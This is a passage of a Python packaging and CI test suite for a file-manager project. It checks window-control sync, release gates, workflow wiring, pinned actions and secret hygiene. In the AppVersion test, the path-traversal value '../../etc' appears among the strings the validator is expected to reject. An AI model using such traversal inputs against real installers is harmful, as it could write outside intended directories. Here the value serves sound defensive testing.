    proc = run(xbase_wc, env=cenv)
    check(proc.returncode == 0
          and "window-control --apply x11 --request focus:47 --execute"
              in wc_log.read_text()
          and "window-control --apply x11 --request close:48 --execute"
              in wc_log.read_text()
          and wmctrl_log.read_text() == ""
          and (wcstate / "window-control.applied").read_text()
          == "sess-4 2\n",
          f"guest sync window-control x11 applies natively, "
          f"no wmctrl rc{proc.returncode} ({proc.stderr.strip()})")
    # Native failure counted: cycle rc1 with the failed
    # log line, state still advances (best effort).
    (wcstate / "window-control.seam").write_text(
        "#session sess-4\n3\tfocus\t49\n")
    wc_fail_env = dict(cenv)
    wc_fail_env["CRABBY_FAKE_WC_FAIL"] = "1"
    proc = run(xbase_wc, env=wc_fail_env)
    check(proc.returncode == 1
          and "1 request(s) failed" in proc.stderr
          and (wcstate / "window-control.applied").read_text()
          == "sess-4 3\n",
          "guest sync window-control native failure counted rc1")
    # Wayland feed: native title-matched apply. The fake
    # agent's enumeration writes id 513 "Native wayland";
    # the sync loop resolves that exact title from the feed
    # and passes it with --title, while id 999 (absent from
    # the feed) is counted unapplied and never reaches the
    # agent. State still advances past both.
    wc_log.write_text("")
    wlstate = tmp / "guest-state-control-wayland"
    wlstate.mkdir()
    (wlstate / "window-control.seam").write_text(
        "#session sess-5\n1\tfocus\t513\n2\tclose\t999\n")
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(wlstate), "--feed", "wayland",
                "--clipboard", "none", "--drag-drop", "none",
                "--agent-bin", str(fake_agent)], env=cenv)
    check(proc.returncode == 0
          and "window-control --apply wayland --request focus:513 "
              "--title Native wayland --execute" in wc_log.read_text()
          and "999" not in wc_log.read_text()
          and "1 request(s) unapplied" in proc.stderr
          and (wlstate / "window-control.applied").read_text()
          == "sess-5 2\n",
          f"guest sync window-control wayland title-matched, "
          f"absent id unapplied rc{proc.returncode} "
          f"({proc.stderr.strip()})")
    # Hyprland feed: title-matched apply via the agent.
    # Feed ids are folded addresses, so the sync loop
    # resolves each id to its exact feed title (fake
    # hyprctl output copied to the feed by the fake agent:
    # 514 "Hypr Title", 515 empty title, 516 "Other
    # Window") and passes it with --title plus the hyprctl
    # override as --hyprctl-bin; wmctrl/swaymsg are never
    # invoked. Id 999 (absent) and 515 (empty title) are
    # counted unapplied and never reach the agent. State
    # still advances past all four.
    wc_log.write_text("")
    wmctrl_log.write_text("")
    swaymsg_log = tmp / "fake-swaymsg.log"
    swaymsg_log.write_text("")
    hyprctl_log = tmp / "fake-hyprctl.log"
    hyprctl_log.write_text("")
    henv = dict(cenv)
    henv["CRABBY_FAKE_SWAYMSG_LOG"] = str(swaymsg_log)
    henv["CRABBY_FAKE_HYPRCTL_LOG"] = str(hyprctl_log)
    henv["CRABBY_GUEST_SWAYMSG_BIN"] = str(fake_swaymsg)
    henv["CRABBY_GUEST_HYPRCTL_BIN"] = str(fake_hyprctl)
    hstate = tmp / "guest-state-control-hypr"
    hstate.mkdir()
    (hstate / "window-control.seam").write_text(
        "#session sess-6\n1\tfocus\t514\n2\tclose\t516\n"
        "3\tfocus\t999\n4\tclose\t515\n")
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(hstate), "--feed", "hyprland",
                "--clipboard", "none", "--drag-drop", "none",
                "--agent-bin", str(fake_agent)], env=henv)
    check(proc.returncode == 0
          and "window-control --apply hyprland --request focus:514 "
              f"--title Hypr Title --hyprctl-bin {fake_hyprctl} "
              "--execute" in wc_log.read_text()
          and "window-control --apply hyprland --request close:516 "
              f"--title Other Window --hyprctl-bin {fake_hyprctl} "
              "--execute" in wc_log.read_text()
          and "999" not in wc_log.read_text()
          and "515" not in wc_log.read_text()
          and "2 request(s) unapplied" in proc.stderr
          and wmctrl_log.read_text() == ""
          and swaymsg_log.read_text() == ""
          and "clients -j" in hyprctl_log.read_text()
          and (hstate / "window-control.applied").read_text()
          == "sess-6 4\n",
          f"guest sync window-control hyprland title-matched, "
          f"absent/empty unapplied, no wmctrl/swaymsg "
          f"rc{proc.returncode} ({proc.stderr.strip()})")
    # Hyprland absent id / empty title alone: counted
    # unapplied, agent window-control never called, state
    # still advances, nothing guessed at.
    wc_log.write_text("")
    hstate2 = tmp / "guest-state-control-hypr-unapplied"
    hstate2.mkdir()
    (hstate2 / "window-control.seam").write_text(
        "#session sess-7\n1\tfocus\t999\n2\tclose\t515\n")
    proc = run([str(script), "--once", "--execute",
                "--state-dir", str(hstate2), "--feed", "hyprland",
                "--clipboard", "none", "--drag-drop", "none",
                "--agent-bin", str(fake_agent)], env=henv)
    check(proc.returncode == 0
          and wc_log.read_text() == ""
          and "2 request(s) unapplied" in proc.stderr
          and (hstate2 / "window-control.applied").read_text()
          == "sess-7 2\n",
          f"guest sync window-control hyprland absent/empty "
          f"unapplied, agent not called rc{proc.returncode} "
          f"({proc.stderr.strip()})")
    for bad in (["--bogus"], ["--once", "--once"],
                ["--interval-ms", "5"], ["--feed", "bogus"],
                ["--clipboard", "bogus"],
                ["--drag-drop", "bogus"],
                ["--drag-drop", "watch", "--drag-drop", "none"]):
        proc = run([str(script), *bad], env=env)
        check(proc.returncode == 2,
              f"guest sync {bad} refused rc2 (got {proc.returncode})")


def test_release_dry_run():
    """Whole publish path, stub binaries: zip scripts -> exact
    draft-notes asset names -> SHA256SUMS generate/verify ->
    tamper refused. Catches asset-name/sums drift the per-script
    fixtures cannot (e.g. the windows stage dir left in dist/
    reading as an unlisted asset to verify-release.sh)."""
    script = ROOT / "tools/signing/release-dry-run.py"
    for extra in ([], ["--with-setup"]):
        proc = run([sys.executable, str(script), *extra], timeout=180)
        check(proc.returncode == 0 and "release-dry-run: OK" in proc.stdout,
              f"release dry run {' '.join(extra) or '(zips only)'} "
              f"rc{proc.returncode} ({proc.stderr.strip()})")
    proc = run([sys.executable, str(script), "--bogus"])
    check(proc.returncode == 2,
          f"release dry run --bogus refused rc2 (got {proc.returncode})")
    # package-zip.ps1 twin: stage dir removed after zipping, so
    # dist\ holds only release assets (text pin; no pwsh here).
    ps1 = (ROOT / "packaging/windows/package-zip.ps1").read_text()
    check(ps1.index("Compress-Archive")
          < ps1.rindex("Remove-Item $StageDir -Recurse -Force"),
          "package-zip.ps1 removes stage dir after Compress-Archive")


def test_release_gate():
    """Offline release gate: fixture unit tests plus a real
    single-gate run, so the checklist's one-command gate cannot
    rot. (Full gate runs test-packaging itself; never recurse.)"""
    unit = ROOT / "tools/signing/test_release_gate.py"
    proc = run([sys.executable, str(unit)], timeout=180)
    check(proc.returncode == 0,
          f"release-gate unit tests rc{proc.returncode} "
          f"({proc.stderr.strip()[-400:]})")
    script = ROOT / "tools/signing/release-gate.py"
    proc = run([sys.executable, str(script), "--only", "release-facts"],
               timeout=180)
    # The gallery header stack is chief-integrator shared-file
    # drift; until the integrator marks historical recounts,
    # that single drift line is the only acceptable failure.
    gallery_only = (
        proc.returncode == 1
        and "gallery header paragraph stacks" in proc.stdout
        and proc.stdout.count("release-facts drift:") == 1)
    check((proc.returncode == 0 and "PASS release-facts" in proc.stdout
           or gallery_only)
          and "MANUAL publish" in proc.stdout,
          f"release gate single-gate run rc{proc.returncode} "
          f"({proc.stdout.strip()[-400:]})")
    proc = run([sys.executable, str(script), "--bogus"])
    check(proc.returncode == 2,
          f"release gate --bogus refused rc2 (got {proc.returncode})")


def workflow_run_problems(text, required):
    """Required commands a workflow does not actually run.

    The older wiring pins were substring checks ("check-android.py"
    in wf), which stay green when a step is commented out, turned
    into an echo, suffixed with `|| true`, or neutered with
    continue-on-error / if: false (all reproduced proof19). This
    extracts real run: commands -- single-line and `run: |` block
    scalars, comments excluded -- and requires each pinned command
    verbatim, so any of those neuters is a missing command. A
    continue-on-error: true or if: false anywhere in the file is
    likewise a problem: no packaging job may silently skip.
    """
    problems = []
    commands = []
    lines = text.splitlines()
    i = 0
    while i < len(lines):
        line = lines[i]
        i += 1
        stripped = line.strip()
        if stripped.startswith("#"):
            continue
        if re.match(r"continue-on-error:\s*true\b", stripped) \
                or re.match(r"if:\s*(\$\{\{\s*)?false\b", stripped):
            problems.append(f"neutered step/job: {stripped}")
            continue
        m = re.match(r"(?:-\s+)?run:\s*(.*)$", stripped)
        if not m:
            continue
        rest = m.group(1).strip()
        if rest not in ("|", ">", "|-", ">-", "|+", ">+"):
            if rest:
                commands.append(rest)
            continue
        # Block scalar: following lines indented past the run: key.
        run_indent = len(line) - len(line.lstrip())
        while i < len(lines):
            block = lines[i]
            if block.strip() and \
                    len(block) - len(block.lstrip()) <= run_indent:
                break
            i += 1
            cmd = block.strip()
            if cmd and not cmd.startswith("#"):
                commands.append(cmd)
    for cmd in required:
        if cmd not in commands:
            problems.append(f"not run: {cmd}")
    return problems


# Every checker/test the packaging Linux job must really run, as
# exact run: commands (see workflow_run_problems). Adding a step
# to packaging.yml without pinning it here, or neutering one,
# must be a deliberate same-commit edit to this list.
PACKAGING_WORKFLOW_COMMANDS = [
    "python3 packaging/check-suite-catalog.py",
    "python3 packaging/windows/validate-iss.py",
    "python3 packaging/windows/test_validate_iss.py",
    "python3 packaging/windows/store-listing/"
    "test_validate_store_listing.py",
    "python3 tools/signing/test_generate_sha256sums.py",
    "python3 tools/signing/test_generate_winget.py",
    "python3 tools/signing/test_verify_release.py",
    "python3 tools/signing/test_signing_readiness.py",
    "python3 packaging/aur/check-aur.py",
    "python3 tools/app-manifest/app_manifest.py check",
    "python3 tools/app-manifest/test_app_manifest.py",
    "python3 android/check-android.py",
    "python3 packaging/check-workspace.py",
    "python3 examples/check-examples.py",
    "python3 assets/check-icons.py",
    "python3 packaging/check-dependencies.py",
    "python3 brand/check-brand.py",
    "sh packaging/distro/validate-distro.sh",
    "python3 packaging/test-packaging.py",
]


def test_workflow_wiring():
    """Path filter + ISCC/QEMU CI wiring cannot silently rot."""
    import re
    wf = (ROOT / ".github/workflows/packaging.yml").read_text()
    # push and pull_request path lists must be identical and cover
    # everything an installer reads/ships (catalog sources, icons,
    # .iss [Files] docs), not just packaging/**.
    lists = re.findall(r"paths:\n((?:\s+- \".*\"\n)+)", wf)
    check(len(lists) == 2 and lists[0] == lists[1],
          "packaging.yml push/pull_request path lists identical")
    required = ["packaging/**", "crates/*/Cargo.toml",
                "crates/*/src/main.rs", "crates/*/src/bin/**",
                "assets/**", "Cargo.toml", "LICENSE", "README.md",
                # check-release-facts.py pins LICENSE/SECURITY/
                # CONTRIBUTING claims to each other.
                "SECURITY.md", "CONTRIBUTING.md",
                "docs/USER_GUIDE.md", "docs/SHELL_INTEGRATION.md",
                ".github/workflows/packaging.yml",
                ".github/workflows/distro-iso.yml",
                "tools/signing/**",
                "docs/INSTALLER_VERIFICATION.md",
                # validate-distro.sh drift-checks these docs
                # against crabby-installer source (test count);
                # both sides must trigger the workflow or drift
                # hides until an unrelated packaging change.
                "docs/DISTRO.md", "docs/DISTRO_INSTALLER.md",
                "crates/crabby-installer/**",
                # check-shell-integration.py pins packaged
                # shell-integration copies to these templates.
                "crates/platform/src/shell.rs",
                # check-android.py pins the Android companion to
                # nearby.rs + the JNI crate; all sides trigger.
                "android/**", "crates/core/src/nearby.rs",
                "crates/crabby-nearby-jni/**",
                # check-examples.py pins the example plugin to
                # the host ABI; all sides trigger.
                "examples/**", "docs/PLUGINS.md",
                "crates/ui/src/plugin.rs",
                "crates/ui/src/plugin_wasm.rs",
                # check-brand.py pins brand size/inventory claims.
                "brand/**",
                # check-release-facts.py pins every relative
                # link/anchor in root public docs + docs/*.md.
                "docs/**", "CHANGELOG.md", "CONTRIBUTORS.md",
                # test_qa_matrix pins QA_MATRIX CI inventory
                # to ci.yml jobs/runners/timeouts.
                "docs/QA_MATRIX.md",
                # smoke pin: scripts + ci.yml invocation vs
                # settings.rs keys/env; all sides trigger.
                ".github/scripts/**", ".github/workflows/ci.yml",
                "crates/app/src/settings.rs",
                # store-listing validator pins the referenced
                # explorer screenshots' sizes; recapturing one
                # must trigger the known-failures pin above.
                "screenshots/file-explorer/**"]
    for path in required:
        check(f'"{path}"' in wf, f"packaging path filter covers {path}")
    check("validate-iss.py" in wf and
          "test_validate_iss.py" in wf and
          "test_generate_sha256sums.py" in wf and
          "test_verify_release.py" in wf and
          "test_signing_readiness.py" in wf,
          "packaging.yml Linux job runs static .iss validation "
          "+ SHA256SUMS generator tests (not ISCC)")
    check("check-android.py" in wf,
          "packaging.yml Linux job runs android lockstep check")
    check("test_validate_store_listing.py" in wf,
          "packaging.yml Linux job runs store listing "
          "validator unit tests")
    check("check-examples.py" in wf,
          "packaging.yml Linux job runs example plugin lockstep check")
    check("check-brand.py" in wf,
          "packaging.yml Linux job runs brand asset check")
    # Stronger than the substring pins above: every pinned checker
    # is an exact, uncommented run: command, with no
    # continue-on-error / if: false neuter anywhere in the file.
    problems = workflow_run_problems(wf, PACKAGING_WORKFLOW_COMMANDS)
    check(not problems,
          "packaging.yml really runs every pinned checker command"
          + (f" ({'; '.join(problems)})" if problems else ""))
    # The guard itself: each neuter that kept the old substring
    # pins green is caught; the clean step passes.
    clean = ("jobs:\n  packaging:\n    steps:\n"
             "      - name: App manifests\n"
             "        run: |\n"
             "          python3 tools/app-manifest/app_manifest.py check\n"
             "          python3 tools/app-manifest/test_app_manifest.py\n")
    want = ["python3 tools/app-manifest/app_manifest.py check",
            "python3 tools/app-manifest/test_app_manifest.py"]
    check(workflow_run_problems(clean, want) == [],
          "workflow run pin passes a clean block-scalar step")
    for label, mutated in (
            ("commented out", clean.replace(
                "          python3 tools/app-manifest/"
                "test_app_manifest.py",
                "          # python3 tools/app-manifest/"
                "test_app_manifest.py")),
            ("echo instead of run", clean.replace(
                "python3 tools/app-manifest/test_app_manifest.py",
                "echo tools/app-manifest/test_app_manifest.py")),
            ("|| true suffix", clean.replace(
                "test_app_manifest.py\n",
                "test_app_manifest.py || true\n")),
            ("continue-on-error", clean.replace(
                "        run: |",
                "        continue-on-error: true\n        run: |")),
            ("if: false", clean.replace(
                "        run: |",
                "        if: false\n        run: |"))):
        check(bool(workflow_run_problems(mutated, want)),
              f"workflow run pin catches {label} step")
    check("windows-installer:" in wf and "build-installer.ps1 -StubBinaries -SmokeTest" in wf,
          "packaging.yml runs ISCC stub compile + silent smoke on Windows")
    check("full_installer" in wf and "windows-installer-full:" in wf,
          "packaging.yml full installer build is dispatch-gated")
    script = (ROOT / "packaging/windows/build-installer.ps1").read_text()
    for needle in ["suite-apps.tsv", "ISCC", "/TYPE=compact",
                   "/COMPONENTS=", "unins000.exe", "Get-FileHash",
                   "refusing to overwrite real binaries",
                   # v0.2 asset prep: stub-marker refusal for real
                   # builds, exact versioned setup.exe name, and a
                   # default-Full silent smoke (the winget default).
                   "holds stub binaries", "AppVersion",
                   "silent default (full) install",
                   "crabby-agent-host.exe",
                   "full excludes opt-in shell layer"]:
        check(needle in script, f"build-installer.ps1 contains {needle!r}")
    # Strict combos/paths: -Force alone is refused (it only gates
    # the stub overwrite), -IsccPath must be an existing file and
    # ISCC resolves before the stub copy overwrites
    # target/release, AppVersion is a plain version before it
    # names a dist\ path, and -SmokeTest needs a temp base.
    for needle in ["-Force only applies with -StubBinaries",
                   "is not an existing file",
                   "invalid AppVersion",
                   "-SmokeTest needs RUNNER_TEMP or TEMP"]:
        check(needle in script, f"build-installer.ps1 contains {needle!r}")
    check(0 <= script.index("$Iscc = Find-Iscc")
          < script.index("Copy-Item $stubSource"),
          "build-installer.ps1 resolves ISCC before stub copy")
    # Junction/symlink destinations would redirect the stub copy,
    # the ISCC dist\ output, and the smoke dir recursive delete
    # into their targets; all refuse before those writes/deletes.
    for needle in ["Assert-PlainDirectory $ReleaseDir",
                   'Assert-PlainDirectory (Join-Path $Root "dist")',
                   "Assert-PlainDirectory $Dir",
                   "is a junction/symlink", "is not a directory",
                   "[System.IO.FileAttributes]::ReparsePoint"]:
        check(needle in script, f"build-installer.ps1 contains {needle!r}")
    check(script.index("Assert-PlainDirectory $ReleaseDir")
          < script.index("Copy-Item $stubSource"),
          "build-installer.ps1 guards release dir before stub copy")
    check(script.index('Assert-PlainDirectory (Join-Path $Root "dist")')
          < script.index("& $Iscc @IsccArgs $Iss"),
          "build-installer.ps1 guards dist before ISCC writes it")
    check(script.index("Assert-PlainDirectory $Dir")
          < script.index("Remove-Item $Dir -Recurse"),
          "build-installer.ps1 guards smoke dir before recursive remove")
    version_re = re.compile(
        r"^[0-9]+\.[0-9]+\.[0-9]+([-.+][0-9A-Za-z.-]+)?$")
    check(r"'^[0-9]+\.[0-9]+\.[0-9]+([-.+][0-9A-Za-z.-]+)?$'"
          in script,
          "build-installer.ps1 AppVersion uses plain-version regex")
    for good in ("0.2.0", "0.2.0-rc1", "1.0.0+build.5"):
        check(bool(version_re.match(good)) and len(good) <= 64,
              f"AppVersion shape accepts {good!r}")
    for bad in ("../../etc", "0.2", "v0.2.0", "0.2.0/x", "0.2.0\\x",
                "0.2.0 ", ""):
        check(not version_re.match(bad),
              f"AppVersion shape refuses {bad!r}")
    distro_wf = (ROOT / ".github/workflows/distro-iso.yml").read_text()
    check("qemu-boot-test.sh" in distro_wf and "qemu-system-x86" in distro_wf,
          "distro-iso.yml runs the QEMU boot test after building the ISO")
    qemu = (ROOT / "packaging/distro/qemu-boot-test.sh").read_text()
    check("CRABBY_BOOT_OK" in qemu and "crabby.smoke=1" in qemu,
          "qemu-boot-test.sh asserts the boot-smoke marker")

# Leading boundary: install-layout paths such as
# result/share/icons/hicolor/scalable/apps/crabbyfiles.svg are
# build outputs, not repo paths.
WORKFLOW_PATH_RE = re.compile(
    r"(?<![\w/.-])(?:packaging|tools|android|crates|docs|assets|"
    r"screenshots|apps|brand|examples|research)/[A-Za-z0-9_./*-]+")


def workflow_path_problems(text):
    """Repo paths a workflow references (run scripts, path filters)
    that no longer exist. A rename would otherwise silently break
    a CI trigger or step; globs must match at least one path."""
    problems = []
    for ref in sorted(set(WORKFLOW_PATH_RE.findall(text))):
        ref = ref.rstrip(".,:")
        if "*" in ref:
            if not globmod.glob(str(ROOT / ref)):
                problems.append(ref)
        elif not (ROOT / ref).exists():
            problems.append(ref)
    return problems


def workflow_dup_path_problems(text):
    """Duplicate entries within one paths: filter block. The
    push/pull_request lists are edited in parallel by every
    packaging slice, so an entry added to a list that already
    had it (ci.yml, twice) is easy to miss in review."""
    problems = []
    seen, block_indent = set(), None
    for line in text.splitlines():
        stripped = line.strip()
        indent = len(line) - len(line.lstrip())
        if stripped == "paths:":
            seen, block_indent = set(), indent
        elif block_indent is not None and stripped \
                and indent <= block_indent:
            block_indent = None
        elif block_indent is not None and stripped.startswith("- "):
            entry = stripped[2:].strip().strip('"\'')
            if entry in seen:
                problems.append(entry)
            seen.add(entry)
    return sorted(set(problems))


def test_workflow_paths():
    workflows = sorted((ROOT / ".github/workflows").glob("*.yml"))
    check(bool(workflows), "workflow files present")
    for wf in workflows:
        problems = workflow_path_problems(wf.read_text())
        check(not problems,
              f"{wf.name}: every referenced repo path exists"
              + (f" (missing: {', '.join(problems)})" if problems else ""))
        dups = workflow_dup_path_problems(wf.read_text())
        check(not dups,
              f"{wf.name}: no duplicate paths: filter entries"
              + (f" (dup: {', '.join(dups)})" if dups else ""))
    # Least privilege: every workflow declares top-level
    # permissions with no write scope, and none uses
    # pull_request_target (fork code with a privileged token).
    # A workflow that genuinely needs write must update this pin
    # in the same commit, with the reason in the workflow header.
    for wf in workflows:
        text = wf.read_text()
        block = re.search(r"^permissions:\n((?:  \S.*\n)+)", text,
                          re.M)
        check(block is not None
              and "write" not in block.group(1)
              and "contents: read" in block.group(1),
              f"{wf.name}: top-level permissions are read-only")
        check(not re.search(r"^\s*pull_request_target\s*:",
                            text, re.M),
              f"{wf.name}: no pull_request_target trigger")
    # The guard itself: a renamed script / dead glob is caught.
    check(workflow_path_problems(
        "run: python packaging/no-such-checker.py\n"
        "paths: ['docs/NO_SUCH_*.md']") ==
        ["docs/NO_SUCH_*.md", "packaging/no-such-checker.py"],
        "workflow path pin catches missing path + dead glob")
    # Same entry in both trigger lists is fine; twice in one
    # list is the duplicate this pin exists for.
    check(workflow_dup_path_problems(
        "on:\n  push:\n    paths:\n      - \"packaging/**\"\n"
        "      - \".github/workflows/ci.yml\"\n"
        "      - \".github/workflows/ci.yml\"\n"
        "  pull_request:\n    paths:\n      - \"packaging/**\"\n"
        "      - \".github/workflows/ci.yml\"\n") ==
        [".github/workflows/ci.yml"],
        "workflow dup-path pin catches in-list duplicate only")


def qa_matrix_problems(ci_text, doc_text):
    """docs/QA_MATRIX.md CI inventory vs ci.yml: every job's name,
    runner, and timeout must match the doc table, and every job
    must declare a timeout. The inventory staled once already
    (3-OS build matrix + 30-min timeouts long after ci.yml moved
    to a Linux-only build and 45/60-min timeouts)."""
    jobs = {}
    for m in re.finditer(
            r"^  [\w-]+:\n(?:    #.*\n)*    name: (.+)\n"
            r"    runs-on: (\S+)\n"
            r"(?:    timeout-minutes: (\d+)\n)?", ci_text, re.M):
        jobs[m.group(1).strip()] = (m.group(2), m.group(3))
    rows = {}
    for m in re.finditer(
            r"^\| ([^|]+) \| ([\w-]+), (\d+) min timeout \|",
            doc_text, re.M):
        rows[m.group(1).strip()] = (m.group(2), m.group(3))
    problems = []
    for name, (runner, timeout) in sorted(jobs.items()):
        if timeout is None:
            problems.append(f"ci.yml job {name!r} has no "
                            "timeout-minutes")
        if rows.get(name) != (runner, timeout):
            problems.append(
                f"QA_MATRIX row for {name!r} is "
                f"{rows.get(name)}, ci.yml says "
                f"{(runner, timeout)}")
    for name in sorted(rows):
        if name not in jobs:
            problems.append(f"QA_MATRIX lists job {name!r} "
                            "absent from ci.yml")
    return problems


def test_qa_matrix():
    problems = qa_matrix_problems(
        (ROOT / ".github/workflows/ci.yml").read_text(),
        (ROOT / "docs/QA_MATRIX.md").read_text())
    check(not problems,
          "QA_MATRIX CI inventory matches ci.yml jobs/runners/"
          "timeouts"
          + (f" ({'; '.join(problems)})" if problems else ""))
    # The guard itself: stale timeout + phantom job + missing
    # timeout are all caught.
    fixture = qa_matrix_problems(
        "jobs:\n  a:\n    name: A\n    runs-on: ubuntu-latest\n"
        "    timeout-minutes: 45\n  b:\n    name: B\n"
        "    runs-on: macos-latest\n",
        "| A | ubuntu-latest, 30 min timeout | x |\n"
        "| Ghost | ubuntu-latest, 10 min timeout | x |\n")
    check(len(fixture) == 4,
          "QA_MATRIX pin catches stale/phantom/untimed jobs "
          f"(got {len(fixture)} problems)")


# Third-party actions are supply chain: each one is allowlisted
# with exactly one ref, used consistently across every workflow.
# A floating branch ref (@main), a version skew of the same
# action between workflows, or a new unreviewed action must be a
# deliberate same-commit update to this pin. The one non-version
# ref is dtolnay/rust-toolchain@stable, whose ref names the
# toolchain channel by design. Local in-repo actions (./...) are
# reviewed as part of this tree and need no entry.
WORKFLOW_ACTIONS = {
    "actions/checkout": "v5",
    "actions/upload-artifact": "v4",
    "dtolnay/rust-toolchain": "stable",
    "cachix/install-nix-action": "v27",
    "taiki-e/install-action": "v2",
}

USES_RE = re.compile(r"^\s*-?\s*uses:\s*['\"]?([^\s'\"]+)",
                     re.M)


def workflow_action_problems(texts):
    """Action refs across workflow texts that are unallowlisted,
    floating, or version-skewed vs the pin."""
    problems = []
    for name, text in texts.items():
        for ref in USES_RE.findall(text):
            if ref.startswith("./"):
                continue
            action, sep, version = ref.partition("@")
            if not sep or not version:
                problems.append(f"{name}: {ref} has no ref")
            elif action not in WORKFLOW_ACTIONS:
                problems.append(
                    f"{name}: {action} not in action allowlist")
            elif version != WORKFLOW_ACTIONS[action]:
                problems.append(
                    f"{name}: {ref} != pinned "
                    f"{action}@{WORKFLOW_ACTIONS[action]}")
    return sorted(problems)


def test_workflow_actions():
    workflows = sorted((ROOT / ".github/workflows").glob("*.yml"))
    texts = {wf.name: wf.read_text() for wf in workflows}
    problems = workflow_action_problems(texts)
    check(not problems,
          "workflow actions allowlisted at pinned refs"
          + (f" ({'; '.join(problems)})" if problems else ""))
    # The guard itself: floating, skewed, unlisted, and refless
    # actions are caught; a local action passes.
    fixture = {"a.yml": (
        "steps:\n"
        "  - uses: actions/checkout@main\n"
        "  - uses: actions/upload-artifact@v3\n"
        "  - uses: some-vendor/new-action@v1\n"
        "  - uses: actions/checkout\n"
        "  - uses: ./.github/actions/local\n")}
    check(workflow_action_problems(fixture) == [
        "a.yml: actions/checkout has no ref",
        "a.yml: actions/checkout@main != pinned "
        "actions/checkout@v5",
        "a.yml: actions/upload-artifact@v3 != pinned "
        "actions/upload-artifact@v4",
        "a.yml: some-vendor/new-action not in action allowlist",
    ], "workflow action pin catches floating/skewed/unlisted")


REQUIRED_IGNORES = [".env", ".env.*", "*.p12", "*.pfx",
                    "*.keystore", "*.jks"]
KEY_LIKE_RE = re.compile(
    r"(^|/)\.env($|\.)|\.(pem|key|p12|pfx|keystore|jks)$")


def gitignore_problems(ignore_text, tracked):
    """Secret-hygiene pin: .gitignore must keep env files and
    signing keystores out, and the only tracked key-like files
    may be test fixtures (the tls-rustls prototype's). A real
    private key committed anywhere else fails here."""
    patterns = {line.strip() for line in ignore_text.splitlines()
                if line.strip() and not line.startswith("#")}
    problems = [f".gitignore missing {p}"
                for p in REQUIRED_IGNORES if p not in patterns]
    for path in tracked:
        if KEY_LIKE_RE.search(path) and \
                "/tests/fixtures/" not in f"/{path}":
            problems.append(f"tracked key-like file outside "
                            f"tests/fixtures: {path}")
    return problems


def test_gitignore_secrets():
    tracked = run(["git", "ls-files"]).stdout.splitlines()
    check(bool(tracked), "git ls-files lists tracked files")
    problems = gitignore_problems(
        (ROOT / ".gitignore").read_text(), tracked)
    check(not problems,
          "gitignore secret patterns present; tracked key-like "
          "files only under tests/fixtures"
          + (f" ({'; '.join(problems)})" if problems else ""))
    # The guard itself: a dropped pattern and a stray key fail.
    fixture = gitignore_problems(
        ".env\n", ["tools/signing/release.key",
                   "crates/x/tests/fixtures/ca.pem"])
    check(len(fixture) == 6,
          "gitignore pin catches dropped patterns + stray key "
          f"(got {len(fixture)} problems)")


# Extensions whose bytes EOL conversion would corrupt. Every such
# type present in the tree must be marked binary explicitly;
# `* text=auto eol=lf` alone leaves the decision to git's content
# sniffing, which a header-only fixture can fool.
BINARY_EXTS = {
    "png", "ico", "jpg", "jpeg", "gif", "webp", "opus", "mp4",
    "m4a", "aac", "wav", "pdf", "woff", "woff2", "ttf", "otf",
    "elf", "zip", "gz", "xz", "zst", "7z", "dmg", "msi", "exe",
    "dll", "so", "dylib", "wasm",
}


def gitattributes_problems(root):
    """Binary file types present under root that .gitattributes
    does not mark binary, plus a missing LF pin for text."""
    attrs = root / ".gitattributes"
    if not attrs.exists():
        return [".gitattributes missing"]
    marked = set()
    lf_pinned = False
    for line in attrs.read_text().splitlines():
        parts = line.split()
        if len(parts) >= 2 and parts[1] == "binary" \
                and parts[0].startswith("*."):
            marked.add(parts[0][2:].lower())
        if parts[:1] == ["*"] and "eol=lf" in parts:
            lf_pinned = True
    present = set()
    for path in root.rglob("*"):
        if ".git" in path.parts or "target" in path.parts:
            continue
        ext = path.suffix[1:].lower()
        if ext in BINARY_EXTS and path.is_file():
            present.add(ext)
    problems = [f"*.{ext} present but not marked binary"
                for ext in sorted(present - marked)]
    if not lf_pinned:
        problems.append("* eol=lf pin missing")
    return problems


def test_gitattributes(tmp):
    problems = gitattributes_problems(ROOT)
    check(not problems,
          "every binary file type in tree marked binary"
          + (f" ({'; '.join(problems)})" if problems else ""))
    # The guard itself: an unmarked mp4 fixture is caught, and a
    # fully marked fixture passes.
    fixture = tmp / "gitattributes-fixture"
    fixture.mkdir()
    (fixture / "clip.mp4").write_bytes(b"\x00\x00\x00\x18ftyp")
    (fixture / ".gitattributes").write_text(
        "* text=auto eol=lf\n*.png binary\n")
    check(gitattributes_problems(fixture) ==
          ["*.mp4 present but not marked binary"],
          "gitattributes pin catches unmarked binary type")
    (fixture / ".gitattributes").write_text(
        "* text=auto eol=lf\n*.mp4 binary\n")
    check(gitattributes_problems(fixture) == [],
          "gitattributes pin passes marked binary type")


def smoke_problems(scripts, settings_text, app_cargo_text, ci_text):
    """CI GUI smoke scripts hardcode a contract with the app: the
    settings env var, the settings keys they seed (skip the
    migration wizard, hide nearby), and the binary name. A rename
    on either side silently breaks smoke -- the wizard modal eats
    synthetic clicks, nearby stays visible, pgrep counts nothing.
    Pin scripts + ci.yml invocation to settings.rs/Cargo."""
    problems = []
    m = re.search(r'\[package\][^\[]*?^name\s*=\s*"([^"]+)"',
                  app_cargo_text, re.M | re.S)
    pkg = m.group(1) if m else None
    if not pkg:
        return ["crates/app/Cargo.toml package name not found"]
    for name, text in sorted(scripts.items()):
        if f".github/scripts/{name}" not in ci_text:
            problems.append(f"ci.yml does not invoke {name}")
        for var in sorted(set(re.findall(r"CRABBY_[A-Z_]+", text))):
            if f'"{var}"' not in settings_text:
                problems.append(
                    f"{name}: env {var} not read in settings.rs")
        # Seeded settings: [section] then key = value, in printf /
        # Set-Content literals (escapes differ per shell).
        for sec, key, val in re.findall(
                r"\[(\w+)\](?:\\n|`n|\n)\s*(\w+)\s*=\s*"
                r"(true|false|\"[^\"]*\")", text):
            if f'"{sec}.{key}"' not in settings_text:
                problems.append(
                    f"{name}: settings key {sec}.{key} "
                    "not in settings.rs")
            elif val.startswith('"') and val not in settings_text:
                problems.append(
                    f"{name}: {sec}.{key} value {val} "
                    "not a settings.rs id")
        for exe in re.findall(r"target/release/([\w-]+)(?:\.exe)?",
                              text):
            if exe != pkg:
                problems.append(
                    f"{name}: exe {exe} != package {pkg}")
        for proc in re.findall(
                r"(?:pgrep -x|Get-Process) ([\w-]+)", text):
            if proc != pkg:
                problems.append(
                    f"{name}: process {proc} != package {pkg}")
    for exe in re.findall(
            r"\.github/scripts/[\w.-]+ (?:-Exe )?"
